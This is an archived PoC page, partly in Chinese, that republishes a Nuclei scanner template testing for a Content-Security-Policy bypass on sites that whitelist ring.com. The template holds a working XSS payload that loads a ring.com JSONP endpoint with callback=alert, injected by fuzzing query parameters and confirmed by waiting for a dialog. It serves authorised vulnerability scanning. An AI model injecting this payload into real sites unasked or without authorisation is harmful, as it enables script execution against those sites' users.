---
title: 'ring-csp-bypass: Content-Security-Policy Bypass - Ring'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Ring
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ring-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/_Neh-4OV2jhV-jCxgs8ddqiDPqEm8QhNVs7JwwFsrjkZ4pRi5OIZeb4gRCQbPx3UCpTBNN5TYkUATXED1M66Zt7hh-VijhMA0Qs
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/toyokumo/ring-middleware-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
---

# ring-csp-bypass: Content-Security-Policy Bypass - Ring

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_Neh-4OV2jhV-jCxgs8ddqiDPqEm8QhNVs7JwwFsrjkZ4pRi5OIZeb4gRCQbPx3UCpTBNN5TYkUATXED1M66Zt7hh-VijhMA0Qs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Ring
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ring-csp-bypass

info:
  name: Content-Security-Policy Bypass - Ring
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ring,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ring.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ring_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://ring.com/partials/consent/sv-SE/strings.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ring_csp_xss == true"
# digest: 4a0a00473045022100c39accf7ce0c6ebe71b11accf3103a8d07bd05749a590af8ee11ed97e18c1f1d02200c9df5d0fb283babf57e2c5bf7cd1f85920573d27797f9ec6a7048671e2093e2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ring-csp-bypass-content-security-policy-bypass-ring.yaml`](../../pocs/2025/2025_ring-csp-bypass-content-security-policy-bypass-ring.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ring-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/toyokumo/ring-middleware-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
